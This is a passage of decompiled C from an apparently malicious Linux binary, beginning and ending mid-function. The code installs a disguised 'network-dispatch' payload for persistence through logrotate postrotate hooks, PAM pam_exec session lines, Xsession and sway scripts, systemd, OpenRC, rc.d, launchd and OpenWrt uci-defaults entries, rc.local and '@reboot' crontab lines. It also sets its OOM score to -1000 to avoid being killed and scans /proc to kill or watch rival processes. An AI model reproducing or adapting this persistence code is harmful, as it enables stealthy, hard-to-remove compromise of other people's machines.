    *(undefined ***)((int)pppuVar8 + -0x20) = local_2020;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x80603b3;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x80603bf;
    uVar7 = FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = uVar7;
    *(undefined4 *)((int)pppuVar8 + -8) = uVar7;
    *(undefined4 *)((int)pppuVar8 + -0xc) = 0x1ed;
    *(char **)((int)pppuVar8 + -0x10) = "/usr/local/bin/watchdog-net";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80603cc;
    FUN_08092970();
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80603d9;
    FUN_0805a086();
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80603e4;
    FUN_0805b7ef();
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80603f1;
    FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80603fe;
    FUN_0805a086();
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x8060409;
    FUN_0805b7ef();
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) = "f %s 0755 root root -\n";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 500;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 500;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_3014;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x806042f;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x806043f;
    FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x806044c;
    FUN_0805a086();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x8060457;
    FUN_0805b7ef();
    *(undefined4 *)((int)pppuVar8 + -4) = extraout_ECX_04;
    *(undefined ***)((int)pppuVar8 + -8) = local_3010;
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) =
         "/var/log/network-dispatch.log {\n    daily\n    rotate 7\n    postrotate\n        [ -x %s ] || %s &\n    endscript\n}\n"
    ;
    *(undefined4 *)((int)pppuVar8 + -0x14) = 400;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 400;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_2020;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x806047d;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x8060489;
    FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x8060490;
    FUN_0805a086();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x806049b;
    FUN_0805b7ef();
    *(char **)((int)pppuVar8 + -4) = "/etc/logrotate.d/network-dispatch";
    *(char **)((int)pppuVar8 + -8) = "/etc/logrotate.d/network-dispatch";
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) = "#!/bin/sh\nexec %s\n";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 400;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 400;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_3014;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x80604c1;
    FUN_08096720();
    local_3014 = (undefined **)0x81433c2;
    *(undefined4 *)((int)pppuVar8 + -4) = 0x80604db;
    uVar7 = FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = uVar7;
    *(undefined4 *)((int)pppuVar8 + -8) = uVar7;
    *(undefined4 *)((int)pppuVar8 + -0xc) = 0x1ed;
    *(undefined ***)((int)pppuVar8 + -0x10) = local_3014;
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80604ee;
    FUN_08092970();
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80604f9;
    FUN_0805b7ef();
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) = "#!/bin/sh\nexec %s\n";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 400;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 400;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_2020;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x806051a;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x8060526;
    FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = extraout_ECX_05;
    *(undefined4 *)((int)pppuVar8 + -8) = extraout_ECX_05;
    *(undefined4 *)((int)pppuVar8 + -0xc) = 0x1ed;
    *(char **)((int)pppuVar8 + -0x10) = "/etc/services.d/network-dispatch/run";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x8060533;
    FUN_08092970();
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x806053e;
    FUN_0805b7ef();
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x806054f;
    FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x8060560;
    FUN_0805bffa();
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) = "session optional pam_exec.so quiet %s\n";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x200;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 0x200;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_2020;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x8060581;
    FUN_08096720();
    for (local_3014 = &PTR_s__etc_pam_d_common_auth_0818e64c; puVar1 = *local_3014,
        puVar1 != (undefined *)0x0; local_3014 = local_3014 + 1) {
      *(undefined4 *)((int)pppuVar8 + -4) = 0x80605a9;
      iVar5 = FUN_08059a45();
      if (iVar5 == 0) {
        *(undefined4 *)((int)pppuVar8 + -4) = 0x80605b4;
        uVar7 = FUN_0805a000();
        *(undefined4 *)((int)pppuVar8 + -4) = uVar7;
        *(undefined4 *)((int)pppuVar8 + -8) = 0x1a4;
        *(undefined4 *)((int)pppuVar8 + -0xc) = 0x441;
        *(undefined **)((int)pppuVar8 + -0x10) = puVar1;
        *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80605c5;
        iVar5 = FUN_080934c0();
        if (-1 < iVar5) {
          local_301c = local_2020;
          *(undefined ***)((int)pppuVar8 + -0x10) = local_301c;
          *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80605e3;
          uVar7 = FUN_0808e9b0();
          *(undefined4 *)((int)pppuVar8 + -8) = uVar7;
          *(undefined ***)((int)pppuVar8 + -0xc) = local_301c;
          *(int *)((int)pppuVar8 + -0x10) = iVar5;
          *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80605f4;
          FUN_08093a10();
          *(int *)((int)pppuVar8 + -0x10) = iVar5;
          *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80605fc;
          FUN_080929c0();
        }
        *(undefined4 *)((int)pppuVar8 + -4) = 0x8060606;
        FUN_0805a086();
      }
    }
    *(undefined ***)((int)pppuVar8 + -4) = local_3014;
    *(undefined ***)((int)pppuVar8 + -8) = local_3010;
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(uint **)((int)pppuVar8 + -0x10) = local_3018;
    *(undefined4 *)((int)pppuVar8 + -0x14) = 400;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 400;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_2c20;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x8060640;
    FUN_08096720();
    ppuVar3 = &PTR_s__etc_X11_Xsession_d_0818e630;
    uVar7 = extraout_EDX_03;
    while( true ) {
      puVar1 = *ppuVar3;
      local_3014 = ppuVar3 + 1;
      if (puVar1 == (undefined *)0x0) break;
      *(undefined4 *)((int)pppuVar8 + -4) = 0x806065f;
      uVar7 = FUN_0805b7ef();
      *(undefined4 *)((int)pppuVar8 + -4) = uVar7;
      *(undefined4 *)((int)pppuVar8 + -8) = uVar7;
      *(undefined **)((int)pppuVar8 + -0xc) = puVar1;
      *(char **)((int)pppuVar8 + -0x10) = "%s/99-network-dispatch.sh";
      *(undefined4 *)((int)pppuVar8 + -0x14) = 0x200;
      *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
      *(undefined4 *)((int)pppuVar8 + -0x1c) = 0x200;
      *(undefined ***)((int)pppuVar8 + -0x20) = local_2020;
      *(undefined4 *)((int)pppuVar8 + -0x24) = 0x806067b;
      FUN_08096720();
      *(undefined4 *)((int)pppuVar8 + -4) = 0x806068b;
      uVar7 = FUN_0805bffa();
      *(undefined4 *)((int)pppuVar8 + -4) = uVar7;
      *(undefined4 *)((int)pppuVar8 + -8) = uVar7;
      *(undefined4 *)((int)pppuVar8 + -0xc) = 0x1ed;
      *(undefined ***)((int)pppuVar8 + -0x10) = local_2020;
      *(undefined4 *)((int)pppuVar8 + -0x14) = 0x8060698;
      FUN_08092970();
      ppuVar3 = local_3014;
      uVar7 = extraout_EDX_04;
    }
    local_3014 = (undefined **)0x81434fb;
    local_3018 = (uint *)0x814350f;
    ppuVar6 = &PTR_s__etc_sway_config_d_0818e620;
    ppuVar3 = (undefined **)"%s/99-network-dispatch.sh";
    while( true ) {
      puVar1 = *ppuVar6;
      if (puVar1 == (undefined *)0x0) break;
      ppuVar3 = local_2820;
      *(undefined4 *)((int)pppuVar8 + -4) = 0x80606dd;
      local_301c = ppuVar6 + 1;
      FUN_0805b7ef();
      *(undefined4 *)((int)pppuVar8 + -4) = extraout_ECX_06;
      *(undefined4 *)((int)pppuVar8 + -8) = extraout_ECX_06;
      *(undefined **)((int)pppuVar8 + -0xc) = puVar1;
      *(undefined ***)((int)pppuVar8 + -0x10) = local_3014;
      *(undefined4 *)((int)pppuVar8 + -0x14) = 0x200;
      *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
      *(undefined4 *)((int)pppuVar8 + -0x1c) = 0x200;
      *(undefined ***)((int)pppuVar8 + -0x20) = local_2020;
      *(undefined4 *)((int)pppuVar8 + -0x24) = 0x80606fe;
      FUN_08096720();
      *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
      *(uint **)((int)pppuVar8 + -0x10) = local_3018;
      *(undefined4 *)((int)pppuVar8 + -0x14) = 400;
      *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
      *(undefined4 *)((int)pppuVar8 + -0x1c) = 400;
      *(undefined ***)((int)pppuVar8 + -0x20) = ppuVar3;
      *(undefined4 *)((int)pppuVar8 + -0x24) = 0x806071f;
      FUN_08096720();
      *(undefined4 *)((int)pppuVar8 + -4) = 0x806072b;
      FUN_0805bffa();
      ppuVar6 = local_301c;
      uVar7 = extraout_EDX_05;
    }
    *(undefined4 *)((int)pppuVar8 + -4) = uVar7;
    *(undefined4 *)((int)pppuVar8 + -8) = uVar7;
    *(undefined ***)((int)pppuVar8 + -0xc) = local_300c;
    *(char **)((int)pppuVar8 + -0x10) = "/bin/sh";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x8060748;
    iVar5 = FUN_080935d0();
    if (iVar5 == 0) {
      ppuVar3 = &PTR_s__etc_systemd_system_network_disp_0818e5c0;
      local_2fb4 = local_2fd4;
      local_2fb0 = 0;
      local_2fac = local_2fcc;
      local_2fa8 = 0;
      while( true ) {
        puVar1 = *ppuVar3;
        ppuVar3 = ppuVar3 + 1;
        if (puVar1 == (undefined *)0x0) break;
        *(undefined4 *)((int)pppuVar8 + -4) = 0x806078d;
        FUN_0805a000();
        *(undefined4 *)((int)pppuVar8 + -4) = 0;
        *(undefined4 **)((int)pppuVar8 + -8) = &local_2fb4;
        *(undefined **)((int)pppuVar8 + -0xc) = puVar1;
        *(undefined4 *)((int)pppuVar8 + -0x10) = 0xffffff9c;
        *(undefined4 *)((int)pppuVar8 + -0x14) = 0x806079e;
        FUN_08093980();
        *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80607a5;
        FUN_0805a086();
      }
    }
    *(undefined4 *)((int)pppuVar8 + -4) = 0x80607bb;
    uVar7 = FUN_0805b7ef();
    *(undefined4 *)((int)pppuVar8 + -4) = uVar7;
    *(undefined4 *)((int)pppuVar8 + -8) = uVar7;
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) = "[General]\nAutoEnable=true\n\n[Policy]\nAutoEnable=%s\n";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 400;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 400;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_2020;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x80607dc;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x80607ec;
    FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x80607f7;
    FUN_0805b7ef();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x8060808;
    FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x8060813;
    FUN_0805b7ef();
    *(undefined4 *)((int)pppuVar8 + -4) = extraout_EDX_06;
    *(undefined4 *)((int)pppuVar8 + -8) = extraout_EDX_06;
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) = "context.exec = [ { path = \"%s\" } ]\n";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 400;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 400;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_2020;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x8060834;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x8060844;
    FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x806084f;
    FUN_0805b7ef();
    *(undefined4 *)((int)pppuVar8 + -4) = extraout_ECX_07;
    *(undefined4 *)((int)pppuVar8 + -8) = extraout_ECX_07;
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) = "node.startup = automatic\n# %s\n";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 400;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 400;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_2020;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x8060870;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x8060880;
    FUN_0805bffa();
    *(undefined ***)((int)pppuVar8 + -4) = ppuVar3;
    *(undefined ***)((int)pppuVar8 + -8) = ppuVar3;
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) =
         "#!/sbin/openrc-run\ncommand=\"%s\"\ncommand_background=true\npidfile=\"/run/network-dispatch.pid\"\ndepend() {\n  need net\n  after firewall\n}\n"
    ;
    *(undefined4 *)((int)pppuVar8 + -0x14) = 600;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 600;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_2020;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x80608a7;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x80608b3;
    uVar7 = FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = uVar7;
    *(undefined4 *)((int)pppuVar8 + -8) = uVar7;
    *(undefined4 *)((int)pppuVar8 + -0xc) = 0x1ed;
    *(char **)((int)pppuVar8 + -0x10) = "/etc/init.d/network-dispatch";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80608c0;
    FUN_08092970();
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80608cd;
    FUN_0805a086();
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80608e4;
    FUN_0805b619();
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80608ef;
    FUN_0805b7ef();
    local_3014 = local_2820;
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) =
         "#!/bin/sh\n. /etc/rc.subr\nname=\"network-dispatch\"\ncommand=\"%s\"\nload_rc_config $name\nrun_rc_command \"$1\"\n"
    ;
    *(undefined4 *)((int)pppuVar8 + -0x14) = 600;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 600;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_3014;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x806091c;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x806092c;
    FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = extraout_ECX_08;
    *(undefined4 *)((int)pppuVar8 + -8) = extraout_ECX_08;
    *(undefined4 *)((int)pppuVar8 + -0xc) = 0x1ed;
    *(char **)((int)pppuVar8 + -0x10) = "/usr/local/etc/rc.d/network-dispatch";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x8060939;
    FUN_08092970();
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x8060944;
    FUN_0805b7ef();
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) =
         "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n<plist version=\"1.0\">\n<dict>\n<key>Label</key><string>com.network.dispatch</string>\n<key>ProgramArguments</key><array><string>%s</string></array>\n<key>RunAtLoad</key><true/>\n<key>KeepAlive</key><true/>\n</dict>\n</plist>\n"
    ;
    *(undefined4 *)((int)pppuVar8 + -0x14) = 800;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 800;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_2020;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x806096b;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x806097b;
    uVar7 = FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = uVar7;
    *(undefined4 *)((int)pppuVar8 + -8) = uVar7;
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) =
         "uci set network-dispatch.main=network-dispatch\nuci set network-dispatch.main.path=%s\nuci commit network-dispatch\n"
    ;
    *(undefined4 *)((int)pppuVar8 + -0x14) = 400;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 400;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_2020;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x806099c;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x80609a8;
    uVar7 = FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = uVar7;
    *(undefined4 *)((int)pppuVar8 + -8) = uVar7;
    *(undefined4 *)((int)pppuVar8 + -0xc) = 0x1ed;
    *(char **)((int)pppuVar8 + -0x10) = "/etc/uci-defaults/network-dispatch";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80609b5;
    FUN_08092970();
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return;
  }
  *(undefined4 *)((int)pppuVar8 + -4) = 0x80609c9;
  FUN_08096780();
}

// ---- FUN_080609d1 @ 080609d1 ----
void FUN_080609d1(void)

{
  int iVar1;
  undefined4 uVar2;
  int in_GS_OFFSET;
  undefined8 uVar3;
  undefined4 local_18;
  undefined4 local_14;
  int local_10;
  
  local_10 = *(int *)(in_GS_OFFSET + 0x14);
  uVar3 = FUN_08059176();
  uVar2 = (undefined4)((ulonglong)uVar3 >> 0x20);
  FUN_080955a0(0xf,(&DAT_0819df3c)[(uint)uVar3 % 0xb],uVar2,uVar2);
  local_18 = 0;
  local_14 = 0;
  FUN_080940e0(4,&local_18);
  iVar1 = FUN_08073250("/proc/self/oom_score_adj","w");
  if (iVar1 != 0) {
    FUN_08073270("-1000",iVar1,iVar1,iVar1);
    FUN_08072c70(iVar1);
  }
  FUN_08094a20(3);
  FUN_08093790("/proc/self/exe");
  if (local_10 != *(int *)(in_GS_OFFSET + 0x14)) {
    FUN_08096780();
  }
  return;
}

// ---- FUN_08060ade @ 08060ade ----
void FUN_08060ade(void)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  int iVar4;
  int in_GS_OFFSET;
  undefined4 local_28;
  undefined4 local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x8060aed;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_08090480();
  if ((iVar1 < 1) && (iVar1 != -1)) {
    FUN_080913c0();
    uVar2 = FUN_08090a30();
    FUN_08060a94(uVar2);
    uVar2 = FUN_08090a40();
    FUN_08060a94(uVar2);
    FUN_08059fa9();
    FUN_0805e762();
    iVar1 = FUN_0807ad40(&local_28,0,&DAT_0805ba27,0);
    if (iVar1 == 0) {
      FUN_0807bf20(local_28);
    }
    iVar1 = FUN_0807ad40(&local_24,0,&DAT_0805d40e,0);
    if (iVar1 == 0) {
      FUN_0807bf20(local_24);
    }
    do {
      while (iVar1 = FUN_0808faf0("/proc"), iVar1 == 0) {
        FUN_080913e0(1);
      }
      while (iVar3 = FUN_0808fc00(iVar1), iVar3 != 0) {
        if (((((byte)(*(char *)(iVar3 + 0xb) - 0x31U) < 9) &&
             (iVar3 = FUN_080697a0(iVar3 + 0xb), 1 < iVar3)) &&
            (iVar4 = FUN_08090a30(), iVar4 != iVar3)) &&
           (((iVar4 = FUN_08090a40(), iVar4 != iVar3 && (iVar3 = FUN_08059141(), iVar3 == 0)) &&
            (iVar3 = FUN_0805cb5a(), iVar3 != 0)))) {
          FUN_0805d397();
          FUN_0805c8e1();
          FUN_0805c0bb();
        }
      }
      FUN_0808f8a0(iVar1);
      FUN_0805d65d();
      FUN_08095010(200000);
    } while( true );
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return;
  }
  FUN_08096780();
}

// ---- FUN_08060c6a @ 08060c6a ----
undefined4 FUN_08060c6a(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  undefined4 extraout_ECX;
  undefined **ppuVar6;
  undefined4 uVar7;
  int in_GS_OFFSET;
  char local_2060 [64];
  undefined1 local_2020 [4096];
  undefined1 local_1020 [4096];
  int local_20;
  
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_08093570("/proc/self/exe",local_2020,0xfff);
  if (0 < iVar1) {
    local_2020[iVar1] = 0;
    iVar1 = FUN_08090a30();
    iVar2 = FUN_08090a20();
    iVar3 = FUN_0808faf0("/proc");
    if (iVar3 != 0) {
      while (iVar4 = FUN_0808fc00(iVar3), iVar4 != 0) {
        if ((((byte)(*(char *)(iVar4 + 0xb) - 0x31U) < 9) &&
            (iVar4 = FUN_080697a0(iVar4 + 0xb), 1 < iVar4)) && (iVar1 != iVar4)) {
          iVar5 = FUN_0805c772();
          if (((iVar5 != 0) &&
              (iVar5 = thunk_FUN_08084380(local_1020,local_2020,iVar5,iVar5), iVar5 == 0)) &&
             ((iVar4 = FUN_08090a00(iVar4), iVar2 != iVar4 && (iVar4 != -1)))) {
            FUN_0805a39a();
            if (local_2060[0] == '\0') {
LAB_08060e0d:
              iVar4 = 0xc;
              do {
                iVar5 = FUN_0805aae0();
                if ((iVar5 < 2) || (iVar4 = iVar4 + -1, iVar4 == 0)) {
                  uVar7 = 1;
                  goto LAB_08060e3e;
                }
              } while (iVar1 != iVar5);
            }
            else {
              iVar4 = thunk_FUN_08084380(local_2060,"init",extraout_ECX,extraout_ECX);
              if (iVar4 != 0) {
                ppuVar6 = &PTR_s_docker_0818e380;
                do {
                  if (*ppuVar6 == (undefined *)0x0) goto LAB_08060e0d;
                  iVar4 = thunk_FUN_08084380(local_2060,*ppuVar6,ppuVar6,ppuVar6);
                  ppuVar6 = ppuVar6 + 1;
                } while (iVar4 != 0);
              }
            }
          }
        }
      }
      uVar7 = 0;
LAB_08060e3e:
      FUN_0808f8a0(iVar3);
      goto LAB_08060e53;
    }
  }
  uVar7 = 0;
LAB_08060e53:
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return uVar7;
  }
  FUN_08096780();
}

// ---- FUN_08060e6e @ 08060e6e ----
void FUN_08060e6e(void)

{
  undefined *puVar1;
  int iVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined4 extraout_ECX;
  undefined4 extraout_ECX_00;
  undefined4 extraout_ECX_01;
  undefined4 extraout_ECX_02;
  undefined4 extraout_ECX_03;
  undefined4 extraout_ECX_04;
  undefined4 extraout_ECX_05;
  undefined4 extraout_ECX_06;
  int in_GS_OFFSET;
  undefined8 uVar5;
  undefined1 *puVar6;
  undefined **local_25c0;
  undefined1 local_25b4 [40];
  byte local_258c;
  undefined1 local_256c [24];
  undefined1 local_2554 [24];
  undefined1 local_253c [96];
  undefined1 local_24dc [512];
  undefined1 local_22dc [700];
  undefined1 local_2020 [4096];
  undefined1 local_1020 [4096];
  int local_20;
  
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  puVar6 = local_2020;
  iVar2 = FUN_08093570("/proc/self/exe",puVar6,0xfff);
  if (0 < iVar2) {
    local_2020[iVar2] = 0;
    iVar2 = FUN_08084a50(puVar6,&DAT_08141b65,iVar2,iVar2);
    if ((((iVar2 == 0) && (iVar2 = FUN_08084a50(puVar6,&DAT_08141b5a,0,0), iVar2 == 0)) &&
        (iVar2 = FUN_08084a50(puVar6,"/usr/local/",0,0), iVar2 == 0)) &&
       (iVar2 = FUN_08084a50(puVar6,"/usr/lib/"), iVar2 == 0)) {
      uVar5 = FUN_08084a50(puVar6,"/lib/",extraout_ECX,extraout_ECX);
      uVar4 = (undefined4)((ulonglong)uVar5 >> 0x20);
      if ((((int)uVar5 == 0) && (iVar2 = FUN_08084a50(puVar6,"/sbin/",uVar4,uVar4), iVar2 == 0)) &&
         (iVar2 = FUN_08084a50(puVar6,"/opt/",0,0), iVar2 == 0)) {
        uVar4 = extraout_ECX_00;
        for (local_25c0 = &PTR_s__usr_local_bin_0818e348; puVar1 = *local_25c0,
            puVar1 != (undefined *)0x0; local_25c0 = local_25c0 + 1) {
          iVar2 = FUN_080936b0(puVar1,local_25b4,local_25c0,local_25c0);
          if (((iVar2 != 0) || (uVar4 = extraout_ECX_01, (local_258c & 1) == 0)) &&
             (iVar2 = FUN_08092900(puVar1,2,iVar2,iVar2), uVar4 = extraout_ECX_02, iVar2 == 0)) {
            uVar4 = FUN_0805d7b4();
            FUN_08096720(local_1020,0x1000,2,0x1000,"%s/%s",puVar1,local_256c,uVar4);
            iVar2 = FUN_0805b4d5();
            uVar4 = extraout_ECX_03;
            if (iVar2 != 0) {
              FUN_0806b070(&DAT_0819a9c0,0x1000,"%s",local_1020);
              FUN_0805d7b4();
              FUN_08096720(local_253c,0x60,2,0x60,"%s.service",local_2554);
              FUN_08096720(local_24dc,0x200,2,0x200,"/etc/systemd/system/%s",local_253c);
              uVar4 = FUN_08096720(local_22dc,700,2,700,
                                   "[Unit]\nDescription=System Service\nAfter=network.target\n\n[Service]\nType=simple\nExecStart=%s\nRestart=always\nRestartSec=10\n\n[Install]\nWantedBy=multi-user.target\n"
                                   ,local_1020);
              uVar3 = FUN_0805a000();
              iVar2 = FUN_080934c0(local_24dc,0x241,0x1a4,uVar3);
              if (-1 < iVar2) {
                FUN_08093a10(iVar2,local_22dc,uVar4,iVar2);
                FUN_080929c0(iVar2);
              }
              FUN_0805b6fd();
              iVar2 = FUN_08059bf6();
              if (iVar2 == 0) {
                uVar4 = FUN_0805a000();
                iVar2 = FUN_080934c0("/etc/rc.local",0x441,0x1ed,uVar4);
                if (-1 < iVar2) {
                  uVar4 = FUN_08096720(local_22dc,0x200,2,0x200,"\n%s &\n",local_1020,iVar2,iVar2);
                  FUN_08093a10(iVar2,local_22dc,uVar4);
                  FUN_080929c0(iVar2);
                }
                FUN_0805a086();
              }
              iVar2 = FUN_08059bf6();
              if (iVar2 == 0) {
                uVar4 = FUN_0805a000();
                iVar2 = FUN_080934c0("/etc/crontab",0x441,0x1a4,uVar4);
                if (-1 < iVar2) {
                  uVar4 = FUN_08096720(local_22dc,0x200,2,0x200,"@reboot %s &\n",local_1020,iVar2,
                                       iVar2);
                  FUN_08093a10(iVar2,local_22dc,uVar4);
                  FUN_080929c0(iVar2);
                }
                FUN_0805a086();
              }
              FUN_08090a40();
              FUN_0805c6e2();
              goto LAB_08061315;
            }
          }
        }
        for (local_25c0 = &PTR_s__tmp_0818e33c; puVar1 = *local_25c0, puVar1 != (undefined *)0x0;
            local_25c0 = local_25c0 + 1) {
          uVar5 = FUN_080936b0(puVar1,local_25b4,uVar4,uVar4);
          uVar3 = (undefined4)((ulonglong)uVar5 >> 0x20);
          if ((((int)uVar5 != 0) || (uVar4 = extraout_ECX_04, (local_258c & 1) == 0)) &&
